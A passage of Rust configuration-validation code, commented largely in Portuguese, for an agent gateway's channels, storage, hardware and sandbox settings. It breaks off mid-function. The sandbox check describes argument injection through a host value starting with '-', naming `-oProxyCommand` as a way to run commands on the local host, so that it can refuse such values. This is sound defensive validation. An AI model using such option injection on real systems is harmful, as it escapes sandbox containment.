/// Os dois segredos do canal LINE (#1050).
///
/// A checagem generica de token acima nao alcanca o LINE: ela procura
/// `bot_token`/`access_token`/`app_token`, e os campos do LINE sao
/// `channel_access_token` e `channel_secret`. Sem esta funcao, um canal LINE
/// pela metade sairia do `config check` sem um unico achado.
///
/// Os dois campos nao sao equivalentes, e a mensagem diz qual e qual:
///
/// - sem `channel_access_token` o canal nao consegue **responder** (o token e
///   o bearer da Messaging API);
/// - sem `channel_secret` o canal nao e sequer construido — `LineChannel::new`
///   o recusa (#1051), porque sem o segredo nao ha como distinguir um webhook
///   do LINE de um POST forjado por quem descobriu a URL.
fn validate_line(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "line" || ch.enabled == Some(false) {
            continue;
        }

        for (campo, env, consequencia) in [
            (
                "channel_access_token",
                "LINE_CHANNEL_ACCESS_TOKEN",
                "the channel will be skipped at boot and cannot reply",
            ),
            (
                "channel_secret",
                "LINE_CHANNEL_SECRET",
                "the channel will be REFUSED at boot: without it a forged POST to /webhooks/line is indistinguishable from a real one",
            ),
        ] {
            let configurado_inline = ch
                .settings
                .get(campo)
                .and_then(serde_json::Value::as_str)
                .is_some_and(|v| !v.trim().is_empty());
            // `var(..).is_ok_and(nao vazio)`, e nao `var_os(..).is_some()`:
            // `var_os` devolve `Some("")` para uma variavel definida como
            // vazia, e o boot usa `resolve_api_key`, que filtra vazio
            // (`provider_keys.rs:155`). Com `var_os` o operador definiria
            // `LINE_CHANNEL_SECRET=""`, veria o check dizer "ok", e o canal
            // nao subiria — o check estaria afirmando o contrario do que o
            // boot faz.
            if configurado_inline || std::env::var(env).is_ok_and(|v| !v.trim().is_empty()) {
                continue;
            }
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "line channel '{name}' is enabled but has no {campo} in config or the {env} env var; {consequencia}"
                ),
            );
        }
    }
}

/// O IRC nao tem token — a identidade e o nick, que num servidor sem NickServ
/// qualquer um pode tomar — entao a checagem generica de credencial nao o
/// alcanca (#1050). O que ele precisa e um servidor e ao menos uma sala; sem
/// qualquer um dos dois e pulado no boot com um `warn!` que so aparece no log.
///
/// E ha uma armadilha de porta: o default do `IrcConfig` e 6667, que e a
/// porta em claro. Ligar `use_tls` sem dizer a porta apontaria TLS para 6667.
/// O bootstrap corrige o default, mas uma porta escrita a mao em desacordo
/// com o `use_tls` continua sendo do operador — e vale avisar.
fn validate_irc(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "irc" || ch.enabled == Some(false) {
            continue;
        }

        let tem_server = ch
            .settings
            .get("server")
            .and_then(serde_json::Value::as_str)
            .is_some_and(|v| !v.trim().is_empty());

        if !tem_server && std::env::var_os("IRC_SERVER").is_none() {
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "irc channel '{name}' is enabled but has no server in config or the IRC_SERVER env var; the channel will be skipped at boot"
                ),
            );
        }

        let salas = ch
            .settings
            .get("channels")
            .and_then(serde_json::Value::as_array)
            .map(|a| a.iter().filter(|v| v.is_string()).count())
            .unwrap_or(0);

        if salas == 0 {
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "irc channel '{name}' is enabled but joins no channels; set `channels = [\"#room\"]` under its settings or it will be skipped at boot"
                ),
            );
        }

        let use_tls = ch
            .settings
            .get("use_tls")
            .and_then(serde_json::Value::as_bool)
            .unwrap_or(false);
        let port = ch.settings.get("port").and_then(serde_json::Value::as_u64);

        if use_tls && port == Some(6667) {
            push_warn(
                findings,
                &format!("channels.{name}.settings.port"),
                format!(
                    "irc channel '{name}' has use_tls = true with port 6667, the cleartext IRC port; TLS servers usually listen on 6697"
                ),
            );
        }
    }
}

/// O Signal nao usa token — a credencial e o numero ja registrado no daemon
/// signal-cli — entao a checagem generica de token nao o alcanca (#1050). O
/// que ele precisa sao dois campos, e sem qualquer um deles o canal e pulado
/// no boot com um `warn!` que so aparece no log.
fn validate_signal(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "signal" || ch.enabled == Some(false) {
            continue;
        }

        for (campo, env) in [
            ("signal_cli_url", "SIGNAL_CLI_URL"),
            ("phone_number", "SIGNAL_PHONE_NUMBER"),
        ] {
            let no_config = ch
                .settings
                .get(campo)
                .and_then(serde_json::Value::as_str)
                .is_some_and(|v| !v.trim().is_empty());
            if no_config || std::env::var_os(env).is_some() {
                continue;
            }
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "signal channel '{name}' is enabled but has no {campo} in config or the {env} env var; the channel will be skipped at boot"
                ),
            );
        }
    }
}

/// O bridge OpenClaw tem **dois** `enabled` independentes, e essa e a
/// armadilha (#1050): o do `ChannelConfig`, que vale para qualquer canal, e o
/// de dentro de `settings`, que e campo do proprio `OpenClawConfig` e tem
/// default `false`. Escrever a secao com `enabled = true` no nivel de fora e
/// **nao** escrever o de dentro deixa o bridge desligado sem uma linha de
/// explicacao — que e exatamente o tipo de silencio que este comando existe
/// para quebrar.
fn validate_openclaw(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "openclaw" || ch.enabled == Some(false) {
            continue;
        }

        let interno = ch
            .settings
            .get("enabled")
            .and_then(serde_json::Value::as_bool)
            .unwrap_or(false);

        if !interno {
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "openclaw bridge '{name}' will NOT start: the channel is enabled but `enabled` inside its settings is missing or false. The bridge has two independent switches; set `enabled = true` under [channels.{name}.settings] as well"
                ),
            );
            continue;
        }

        // Com o bridge de fato ligado, o `ws_url` e a unica coisa que pode
        // estar obviamente errada sem que o operador perceba: o cliente
        // reconecta para sempre e so aparece como "disconnected".
        let ws_url = ch
            .settings
            .get("ws_url")
            .and_then(serde_json::Value::as_str)
            .unwrap_or("ws://127.0.0.1:18789");

        if !ws_url.starts_with("ws://") && !ws_url.starts_with("wss://") {
            push_warn(
                findings,
                &format!("channels.{name}.settings.ws_url"),
                format!(
                    "openclaw bridge '{name}' has ws_url '{ws_url}', which is not a WebSocket URL. The client will retry forever and the bridge will read as disconnected"
                ),
            );
        }
    }
}

/// O `homeserver_url` do Matrix nao e credencial, entao a checagem generica
/// de token nao o alcanca (#1050) — e sem ele o canal e pulado no boot com um
/// `warn!` que so aparece no log.
fn validate_matrix(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    for (name, ch) in channels {
        if ch.channel_type != "matrix" || ch.enabled == Some(false) {
            continue;
        }

        let tem_url = ch
            .settings
            .get("homeserver_url")
            .and_then(serde_json::Value::as_str)
            .is_some_and(|v| !v.trim().is_empty());

        if !tem_url && std::env::var_os("MATRIX_HOMESERVER_URL").is_none() {
            push_warn(
                findings,
                &format!("channels.{name}"),
                format!(
                    "matrix channel '{name}' is enabled but has no homeserver_url in config or the MATRIX_HOMESERVER_URL env var; the channel will be skipped at boot"
                ),
            );
        }
    }
}

fn validate_storage(
    storage: &crate::model::StorageConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    use crate::model::{MAX_PATCH_BYTES_MAX, MAX_PATCH_BYTES_MIN, StorageBackend};

    // max_patch_bytes must be in [1 MiB, 5 GiB] — covers reasonable
    // operator overrides and prevents pathological values that would
    // accept a body the gateway could not commit (files.size_bytes
    // CHECK caps at 5 GiB in migration 003).
    if storage.max_patch_bytes < MAX_PATCH_BYTES_MIN {
        push_err(
            findings,
            "storage.max_patch_bytes",
            format!(
                "storage.max_patch_bytes ({}) must be >= {MAX_PATCH_BYTES_MIN} bytes (1 MiB)",
                storage.max_patch_bytes
            ),
        );
    } else if storage.max_patch_bytes > MAX_PATCH_BYTES_MAX {
        push_err(
            findings,
            "storage.max_patch_bytes",
            format!(
                "storage.max_patch_bytes ({}) must be <= {MAX_PATCH_BYTES_MAX} bytes (5 GiB, aligns with files.size_bytes CHECK)",
                storage.max_patch_bytes
            ),
        );
    }

    match storage.backend {
        StorageBackend::Local => {
            // staging_dir + local_fs_root are resolved at bootstrap
            // with a default — no hard requirement at config-check
            // time beyond "both are paths we can write to". Skip
            // filesystem probing to keep `config check` side-effect
            // free (operator runs this in CI where the target dirs
            // may not exist yet).
        }
        StorageBackend::S3 => {
            let Some(s3) = storage.s3.as_ref() else {
                push_err(
                    findings,
                    "storage.s3",
                    "storage.backend = \"s3\" but the [storage.s3] block is missing".into(),
                );
                return;
            };
            if s3.bucket.as_deref().unwrap_or("").trim().is_empty() {
                push_err(
                    findings,
                    "storage.s3.bucket",
                    "storage.s3.bucket is required when backend = \"s3\"".into(),
                );
            }
            if s3.region.as_deref().unwrap_or("").trim().is_empty() {
                push_err(
                    findings,
                    "storage.s3.region",
                    "storage.s3.region is required when backend = \"s3\"".into(),
                );
            }
            if let Some(ep) = s3.endpoint.as_deref()
                && !ep.starts_with("http://")
                && !ep.starts_with("https://")
            {
                push_warn(
                    findings,
                    "storage.s3.endpoint",
                    format!(
                        "storage.s3.endpoint should be http:// or https:// (got `{}`)",
                        sanitise_for_display(ep)
                    ),
                );
            }
        }
        StorageBackend::None => {
            push_warn(
                findings,
                "storage.backend",
                "storage.backend = \"none\" disables tus upload commit; POST /v1/uploads PATCH will answer 503".into(),
            );
        }
    }
}

/// hardware (ADR 0020 / #1126): validate the MQTT transport config.
///
/// O broker precisa ser um `host:port` válido — o adapter conecta no boot
/// e um endereço mal-formado viraria um crash/silêncio tarde demais. O
/// `password_env` é presence-only: nunca ecoamos o valor (ele nem passa
/// por aqui — config carrega só o nome da env var).
fn validate_hardware(
    hardware: &crate::model::HardwareConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    if let Some(mqtt) = &hardware.mqtt {
        valida_mqtt(mqtt, findings, push_err);
    }
    if let Some(ha) = &hardware.home_assistant {
        valida_home_assistant(ha, findings, push_err);
    }
    if let Some(automacoes) = &hardware.automations {
        valida_automacoes(automacoes, findings, push_err);
    }
}

/// `agent.sandbox` (#1225): every finding here describes a config that parses
/// and boots but does NOT contain what the operator thinks it contains.
///
/// Two shapes of failure live here. The loud one is a contention that is on
/// and inert (an empty allowlist, `elevated` covering the only wrapped tool).
/// The dangerous one is a value that stops being data and becomes an
/// **option**: `sh_quote` guarantees one token, and a token starting with `-`
/// is still read as a flag by `ssh` and by `docker run` — see
/// [`crate::sandbox::parece_opcao`].
///
/// The redaction invariant holds trivially: nothing in this section is a
/// secret. `ssh_host` is never echoed — it names infrastructure, and the
/// findings only need to say whether it is present and whether it is shaped
/// like a host. Tool names ARE echoed: they are not secrets, and naming the
/// typo is the whole point of the finding.
fn validate_sandbox(
    agent: &crate::model::AgentConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    use crate::sandbox::{
        SandboxBackendKind, SandboxMode, TOOLS_SANDBOXAVEIS, TOOLS_SO_NO_HOST, parece_opcao,
    };
    let sb = &agent.sandbox;
    if sb.mode == SandboxMode::Off {
        // `off` is the default and the whole section is inert; flagging the
        // other fields here would nag every operator who left a backend
        // configured while temporarily turning the sandbox off.
        return;
    }

    // Non-unix: the BashTool picks `powershell -Command` and would be handed a
    // POSIX-quoted line. `wrap_command` refuses fail-closed there, so this is
    // an Error and not a Warning — the sandbox simply cannot work.
    if cfg!(windows) {
        push_err(
            findings,
            "agent.sandbox.mode",
            "agent.sandbox is unix-only: outside unix the bash tool runs commands through \
             `powershell -Command`, which does not reparse the POSIX quoting the sandbox emits. \
             wrap_command refuses fail-closed, so every command would be blocked. Use `off`."
                .to_string(),
        );
    }

    // mode != off without a backend: `wrap_command` fails closed on EVERY
    // command, so the agent loses `bash` entirely. Safe, and useless.
    if sb.backend.is_none() {
        push_err(
            findings,
            "agent.sandbox.backend",
            "agent.sandbox.mode is not `off` but agent.sandbox.backend is unset; every sandboxed \
             command will fail closed. Set it to `docker`, `podman` or `ssh`."
                .to_string(),
        );
    }

    // `image` is a positional argument of `docker run`. A value starting with
    // `-` is parsed as an option and shifts every positional after it.
    if let Some(img) = sb.image.as_deref().map(str::trim)
        && parece_opcao(img)
    {
        push_err(
            findings,
            "agent.sandbox.image",
            "agent.sandbox.image starts with `-`, so `docker run`/`podman run` would read it as \
             an OPTION instead of the image name, shifting every positional after it. No real \
             image name starts with `-`; the value is refused and the default image is used."
                .to_string(),
        );
    }

    if sb.backend == Some(SandboxBackendKind::Ssh) {
        let host = sb.ssh_host.as_deref().map(str::trim).unwrap_or("");
        if host.is_empty() {
            push_err(
                findings,
                "agent.sandbox.ssh_host",
                "agent.sandbox.backend=ssh requires agent.sandbox.ssh_host; without it no backend \
                 is built and every sandboxed command fails closed."
                    .to_string(),
            );
        } else if parece_opcao(host) {
            // The host sits BEFORE `--` in `ssh {host} -- sh -lc ...`, so a
            // token starting with `-` is an ssh option, not a destination.
            // `-oProxyCommand=...` executes on the LOCAL host, which is the
            // exact inverse of what the sandbox is for — and it skips the
            // safety gate, which already ran on the inner command.
            push_err(
                findings,
                "agent.sandbox.ssh_host",
                "agent.sandbox.ssh_host starts with `-`, so `ssh` would read it as an OPTION \
                 rather than a destination. Options such as -oProxyCommand execute on the LOCAL \
                 host, bypassing the containment entirely. The value is refused and no backend \
                 is built."
                    .to_string(),
            );
        }

        // Unconditional: the operator has to read this once even with a
        // perfectly coherent SSH section, because the word "sandbox" in the
        // key name promises something this backend does not do.
        push_warn(
            findings,
            "agent.sandbox.backend",
            "agent.sandbox.backend=ssh is REMOTE EXECUTION, not containment: it isolates the \
             LOCAL host only. The command runs on the remote machine with everything that SSH \
             user can do, with full network and full filesystem. Use `docker`/`podman` if you \
             want a sandbox."
                .to_string(),
        );

        // #1225 S3 (ADR 0019): the SSH branch of `wrap_command` builds
        // `ssh <host> -- sh -lc ...` and has no way to honor either flag —
        // there is no `--network none` and no mount in an ssh session. Both
        // default to `true`, so a bare `backend: ssh` reads as "network off,
        // workdir contained" and neither is true. The runtime refuses every
        // sandboxed command fail-closed until both are an explicit `false`
        // (the operator's acknowledgement that ssh is remote execution
        // WITHOUT network/mount isolation), so this is an Error, one per key
        // that is on, naming the key and the action.
        for (ligada, chave) in [
            (sb.network_disabled, "agent.sandbox.network_disabled"),
            (sb.mount_workdir, "agent.sandbox.mount_workdir"),
        ] {
            if ligada {
                push_err(
                    findings,
                    chave,
                    format!(
                        "{chave}=true cannot be honored by agent.sandbox.backend=ssh: ssh is \
                         remote execution with no network or mount isolation, so every \
                         sandboxed command fails closed until you acknowledge that explicitly \
                         with agent.sandbox.network_disabled=false and \
                         agent.sandbox.mount_workdir=false (or switch to docker/podman for \
                         real containment)."
                    ),
                );
            }
        }
    }

    // `elevated` is the escape hatch: those tools run on the HOST. With no
    // confirmation channel the escape hatch is also unattended.
    if !sb.elevated.is_empty() && !agent.tool_confirmation_enabled {
        push_warn(
            findings,
            "agent.sandbox.elevated",
            format!(
                "agent.sandbox.elevated lists {} tool(s) that run on the host, outside the \
                 sandbox, while agent.tool_confirmation_enabled=false — the escape hatch is only \
                 single-gated (safety denylist) and nobody is asked before it is used.",
                sb.elevated.len()
            ),
        );
    }

    // `mode = all` + every wrapped tool elevated == `mode = off` with extra
    // steps. Today that is a one-item list, so it is easy to do by accident.
    if sb.mode == SandboxMode::All
        && TOOLS_SANDBOXAVEIS
            .iter()
            .all(|t| sb.elevated.iter().any(|e| e.trim() == *t))
    {
        push_warn(
            findings,
            "agent.sandbox.elevated",
            format!(
                "agent.sandbox.mode=all but agent.sandbox.elevated covers every tool the sandbox \
                 can wrap today ({}), so nothing is sandboxed at all — the section is equivalent \
                 to mode=off.",
                TOOLS_SANDBOXAVEIS.join(", ")
            ),
        );
    }

    // `allowlist` with an empty list sandboxes nothing: the section is on,
    // reads as on, and wraps zero commands. Same failure mode as #1225.
    if sb.mode == SandboxMode::Allowlist && sb.sandboxed_tools.is_empty() {
        push_warn(
            findings,
            "agent.sandbox.sandboxed_tools",
            "agent.sandbox.mode=allowlist with an empty agent.sandbox.sandboxed_tools sandboxes \
             nothing; every tool keeps running on the host."
                .to_string(),
        );
    }

    // A name the sandbox cannot act on is a silent no-op, and a typo
    // (`Bash`, ` bash`) looks identical to a working entry in the file.
    // Names are compared trimmed; case is NOT normalised, because the tool
    // registry is case-sensitive and pretending otherwise would be a lie.
    let cobertas = TOOLS_SANDBOXAVEIS.join("`, `");
    for (campo, entradas) in [
        ("agent.sandbox.sandboxed_tools", &sb.sandboxed_tools),
        ("agent.sandbox.elevated", &sb.elevated),
    ] {
        for entrada in entradas {
            let nome = entrada.trim();
            if TOOLS_SANDBOXAVEIS.contains(&nome) {
                continue;
            }
            // #1225 S2: the entry is a real tool that spawns on the host
            // WITHOUT consulting the policy. Not a typo: the operator read
            // `mode = all` as "everything" and listed one. Same severity (the
            // entry is a no-op), honest message — and only here, when the
            // config SHOWS the misunderstanding. A coherent section gets no
            // Warning: `--strict` promotes Warning to exit 2, and the only
            // way to clear an unconditional notice would be `mode = off`,
            // i.e. pressure toward the less secure state. The notice every
            // operator reads once is the startup `warn!`, not this finding.
            if TOOLS_SO_NO_HOST.contains(&nome) {
                push_warn(
                    findings,
                    campo,
                    format!(
                        "{campo} entry {nome:?} runs on the HOST whatever agent.sandbox.mode is: \
                         it never consults the sandbox policy (only `{cobertas}` does — see \
                         #1225), so the entry has no effect. Next step: remove it and read \
                         `mode = all` as containment for `{cobertas}` only; if {} must not touch \
                         this host, contain the gateway process itself (container/VM) until \
                         #1225 routes them through the sandbox.",
                        TOOLS_SO_NO_HOST.join("/")
                    ),
                );
                continue;
            }
            push_warn(
                findings,
                campo,
                format!(
                    "{campo} entry {nome:?} is not a tool the sandbox can wrap today (only {}); \
                     the entry has no effect. Names are case-sensitive.",
                    TOOLS_SANDBOXAVEIS.join(", ")
                ),
            );
        }
    }
}

/// #1127: a URL do HA precisa de esquema http/https e host — é ela que o
/// guard de SSRF (`vet_url`) vai vetar e pinar no boot. O `token_env` é
/// presença-e-conteúdo: o HA API não tem modo anônimo, e config que cita
/// env vazia/inexistente sobe com o adapter morto e o registry vazio —
/// melhor o operador ver isso antes de reiniciar.
fn valida_home_assistant(
    ha: &crate::model::HaConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    let Ok(url) = url::Url::parse(&ha.url) else {
        push_err(
            findings,
            "hardware.home_assistant.url",
            format!(
                "hardware.home_assistant.url ({:?}) is not a valid URL",
                ha.url
            ),
        );
        return;
    };
    let scheme = url.scheme();
    if scheme != "http" && scheme != "https" {
        push_err(
            findings,
            "hardware.home_assistant.url",
            format!(
                "hardware.home_assistant.url ({:?}) must use http or https (got {scheme:?})",
                ha.url
            ),
        );
    }
    if url.host_str().is_none_or(str::is_empty) {
        push_err(
            findings,
            "hardware.home_assistant.url",
            format!("hardware.home_assistant.url ({:?}) has no host", ha.url),
        );
    }
    if ha.token_env.trim().is_empty() {
        push_err(
            findings,
            "hardware.home_assistant.token_env",
            "hardware.home_assistant.token_env must be non-empty (HA has no anonymous API)"
                .to_string(),
        );
    }
}

/// #1128: o diretório de regras precisa existir como valor — config que
/// cita `dir` vazio sobe com o motor sem regras e ninguém percebe. O teto
/// tem que ser uma das três formas canônicas (`r0`/`r1`/`r2`): um typo
/// ("R2" maiúsculo é aceito no engine, mas "r3" não é um teto — R3+ nem
/// existe aqui) vira erro na carga, não um teto silenciosamente mais alto.
fn valida_automacoes(
    automacoes: &crate::model::AutomationsConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    if automacoes.dir.trim().is_empty() {
        push_err(
            findings,
            "hardware.automations.dir",
            "hardware.automations.dir must be non-empty (the rules directory)".to_string(),
        );
    }
    match automacoes.risk_ceiling.trim().to_ascii_lowercase().as_str() {
        "r0" | "r1" | "r2" => {}
        outro => push_err(
            findings,
            "hardware.automations.risk_ceiling",
            format!(
                "hardware.automations.risk_ceiling ({:?}) must be one of \"r0\", \"r1\", \"r2\" (got {:?}) — R3+ is not configurable for automations",
                automacoes.risk_ceiling, outro
            ),
        ),
    }
}

fn valida_mqtt(
    mqtt: &crate::model::MqttConfig,
    findings: &mut Vec<Finding>,
    push_err: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    let (host, port) = match mqtt.broker.rsplit_once(':') {
        Some((host, port)) => (host, port),
        None => {
            push_err(
                findings,
                "hardware.mqtt.broker",
                format!(
                    "hardware.mqtt.broker ({:?}) must be `host:port` (e.g. \"127.0.0.1:1883\")",
                    mqtt.broker
                ),
            );
            return;
        }
    };
    if host.trim().is_empty() {
        push_err(
            findings,
            "hardware.mqtt.broker",
            format!("hardware.mqtt.broker ({:?}) has an empty host", mqtt.broker),
        );
    }
    match port.trim().parse::<u16>() {
        Ok(0) => push_err(
            findings,
            "hardware.mqtt.broker",
            format!(
                "hardware.mqtt.broker ({:?}) port 0 is not connectable",
                mqtt.broker
            ),
        ),
        Err(_) => push_err(
            findings,
            "hardware.mqtt.broker",
            format!(
                "hardware.mqtt.broker ({:?}) port {:?} is not a number in [1, 65535]",
                mqtt.broker, port
            ),
        ),
        Ok(_) => {}
    }
    if mqtt.client_id_prefix.trim().is_empty() {
        push_err(
            findings,
            "hardware.mqtt.client_id_prefix",
            "hardware.mqtt.client_id_prefix must be non-empty".to_string(),
        );
    }
}

/// Placeholders clasicos de `.env.example`/templating que NUNCA devem virar
/// config_dir real (originem #303; consumidos aqui e pelo `ConfigLoader`
/// na ingestao da env — #1620).
pub(crate) const PLACEHOLDER_NEEDLES: &[&str] =
    &["/custom/config/path", "/path/to/", "/your-", "change-me"];

/// `true` quando o path contem um placeholder de exemplo. Fonte unica usada
/// pelo `validate_config_dir` (inspecao) e pelo `ConfigLoader` (ingestao).
pub(crate) fn config_dir_e_placeholder(dir: &std::path::Path) -> bool {
    // substring lookup — we deliberately avoid pulling `regex` for four substrings.
    let display = dir.to_string_lossy();
    PLACEHOLDER_NEEDLES
        .iter()
        .any(|needle| display.contains(needle))
}

/// Pure validation of the config directory path. Separated from the
/// loader/env read so it can be unit-tested without touching process state.
///
/// `env_explicitly_set` is `true` when the user set `GARRAIA_CONFIG_DIR`
/// (or whichever env var produced this path) directly — in that case a
/// missing directory is suspicious. When `false`, we assume the loader
/// fell back to a default location and skip the missing-dir warning to
/// avoid spooking fresh installs that haven't run anything yet.
///
/// Findings:
/// - `CONFIG_DIR_PLACEHOLDER`: matches a known placeholder leaked from
///   `.env.example` (`/custom/config/path`) or generic templating
///   patterns (`/path/to/`, `your-`, `change-me`). Always warn.
/// - `CONFIG_DIR_MISSING`: gated on `env_explicitly_set`. Warns when the
///   resolved path does not exist on disk.
fn validate_config_dir_inner(dir: &std::path::Path, env_explicitly_set: bool) -> Vec<Finding> {
    let mut findings = Vec::new();
    let display = dir.to_string_lossy();

    if config_dir_e_placeholder(dir) {
        findings.push(Finding {
            severity: Severity::Warning,
            field: "config_dir".to_owned(),
            message: format!(
                "config directory `{}` looks like a placeholder copied from `.env.example`. \
                 Unset `GARRAIA_CONFIG_DIR` or point it at a real path before starting the gateway.",
                display
            ),
        });
    }

    if env_explicitly_set && !dir.exists() {
        findings.push(Finding {
            severity: Severity::Warning,
            field: "config_dir".to_owned(),
            message: format!(
                "config directory `{}` was set via GARRAIA_CONFIG_DIR but does not exist on disk",
                display
            ),
        });
    }

    findings
}

/// A chave de `channels` do canal `whatsapp_linked` (ADR 0023). Escrita por
/// extenso porque `garraia-config` nao depende de `garraia-channels`; e o
/// mesmo `CONFIG_KEY` que o gateway le em `settings_from_config`.
const WHATSAPP_LINKED_TYPE: &str = "whatsapp_linked";

/// Quantas entradas de uma lista de identidades (`owners`, `allow`) contam
/// como declaradas: strings nao vazias apos `trim`. E o filtro minimo que o
/// gateway aplica (`identidades_da_secao` descarta nao-string e vazio antes
/// de normalizar); esta crate nao depende do gateway, entao espelha so essa
/// parte — um `owners: [5511999998888]` sem aspas (inteiro em YAML) conta
/// zero aqui como conta zero la (review C3/F-5 da #1329).
fn identidades_declaradas(section: &crate::model::ChannelConfig, chave: &str) -> usize {
    section
        .settings
        .get(chave)
        .and_then(serde_json::Value::as_array)
        .map(|itens| {
            itens
                .iter()
                .filter(|v| v.as_str().is_some_and(|s| !s.trim().is_empty()))
                .count()
        })
        .unwrap_or(0)
}

/// Nucleo puro do check da secao `execution` (ADR 0024 / #1329).
///
/// Recebe o resultado da leitura da env em vez de le-la, para o teste poder
/// cobrir os achados sem `set_var`. Quatro regras:
///
/// - env invalida e **Error** em `execution.profile`: o `ConfigLoader::load`
///   recusa a mesma env e o gateway nao sobe (fail-closed, nunca `standard`
///   em silencio). O check diz isso antes do boot.
/// - valor invalido de `execution.profile` no **arquivo** e o mesmo
///   **Error**: o serde recusa o arquivo e o gateway nao sobe;
///   `ConfigLoader::load_para_o_check` carrega o resto e marca o valor
///   (`perfil_invalido_no_arquivo`) para o relatorio existir (exit 2, nao
///   exit 65 "corrija a sintaxe").
/// - `pod_root` so tem efeito em `isolated-pod`; declarado em `standard`, ou
///   relativo, e **Warning** — a raiz do MCP `filesystem` continua sendo
///   `agent.file_roots` / `<data_dir>/workspace`, e um caminho relativo
///   depende do cwd de quem subiu o processo.
/// - `channels.whatsapp_linked.owners` preenchido em `standard` e
///   **Warning**: `owners` so confere o perfil completo em `isolated-pod`;
///   fora dele e uma lista que nao libera nada, e o operador precisa saber
///   que nao liberou.
///
/// Nada aqui e segredo: o perfil, a origem e o caminho sao ecoados; as
/// identidades em `owners` NAO — so a contagem, que e o que a mensagem
/// precisa.
fn validate_execution(
    execution: &crate::execution::ExecutionConfig,
    env: &PerfilDaEnv,
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
) -> Vec<Finding> {
    use crate::execution::PROFILE_ENV;

    let mut findings = Vec::new();
    if let Some(e) = execution.perfil_invalido_no_arquivo() {
        findings.push(Finding {
            severity: Severity::Error,
            field: "execution.profile".into(),
            message: format!(
                "{e} (value in the config file; the file spelling is exact, lowercase); \
                 the gateway refuses to boot with this value (fail-closed) — fix or remove \
                 execution.profile"
            ),
        });
    }
    let perfil = match env {
        Ok(Some(p)) => *p,
        Ok(None) => execution.perfil(),
        Err(e) => {
            findings.push(Finding {
                severity: Severity::Error,
                field: "execution.profile".into(),
                message: format!(
                    "{e}; the gateway refuses to boot with this value (fail-closed) — fix or \
                     unset {PROFILE_ENV}"
                ),
            });
            execution.perfil()
        }
    };

    if let Some(root) = execution.pod_root() {
        if !perfil.is_isolated_pod() {
            findings.push(Finding {
                severity: Severity::Warning,
                field: "execution.pod_root".into(),
                message: format!(
                    "execution.pod_root ({}) is set but the effective profile is `{perfil}`; \
                     pod_root so vale em isolated-pod — it is ignored now, and the MCP \
                     filesystem root stays agent.file_roots / <data_dir>/workspace",
                    root.display()
                ),
            });
        }
        if !root.is_absolute() {
            findings.push(Finding {
                severity: Severity::Warning,
                field: "execution.pod_root".into(),
                message: format!(
                    "execution.pod_root ({}) is not an absolute path; it would resolve \
                     against the working directory of whoever started the process. Use an \
                     absolute pod-local path (e.g. /workspace)",
                    root.display()
                ),
            });
        }
    }

    if !perfil.is_isolated_pod() {
        let mut nomes: Vec<&String> = channels
            .iter()
            .filter(|(_, ch)| ch.channel_type == WHATSAPP_LINKED_TYPE)
            .map(|(name, _)| name)
            .collect();
        nomes.sort();
        for name in nomes {
            let Some(ch) = channels.get(name) else {
                continue;
            };
            let donos = identidades_declaradas(ch, "owners");
            if donos == 0 {
                continue;
            }
            findings.push(Finding {
                severity: Severity::Warning,
                field: format!("channels.{name}.owners"),
                message: format!(
                    "channels.{name}.owners lists {donos} identit{} but the effective \
                     execution profile is `{perfil}`; owners so tem efeito em isolated-pod — \
                     in `standard` nobody gets the full profile and every admitted sender \
                     stays on default_mode",
                    if donos == 1 { "y" } else { "ies" }
                ),
            });
        }
    }

    findings
}

/// O sufixo de JID que uma identidade de `owners`/`allow` nao pode ter.
///
/// O canal identifica um remetente com numero pelos DIGITOS
/// (`identidade_do_remetente` normaliza `sender_phone`), e so cai no JID cru
/// quando o remetente e `@lid` (sem numero). Uma entrada
/// `<digitos>@s.whatsapp.net` contem `@`, entao a normalizacao a mantem
/// verbatim — e ela nunca casa com ninguem: o remetente com numero chega
/// como digitos, e o `@lid` chega com outro sufixo. Fail-closed, mas em
/// silencio (o turno so loga `perfil=padrao`), e e por isso que o check
/// avisa (F-4 da auditoria da #1329).
const SUFIXO_JID_DE_NUMERO: &str = "@s.whatsapp.net";

/// Avisa quando `channels.<whatsapp_linked>.owners`/`allow` tem entradas na
/// forma `<digitos>@s.whatsapp.net`, em qualquer perfil. So a contagem sai
/// na mensagem — nunca a identidade.
fn validate_whatsapp_linked_identidades(
    channels: &std::collections::HashMap<String, crate::model::ChannelConfig>,
    findings: &mut Vec<Finding>,
    push_warn: &impl Fn(&mut Vec<Finding>, &str, String),
) {
    let mut nomes: Vec<&String> = channels
        .iter()
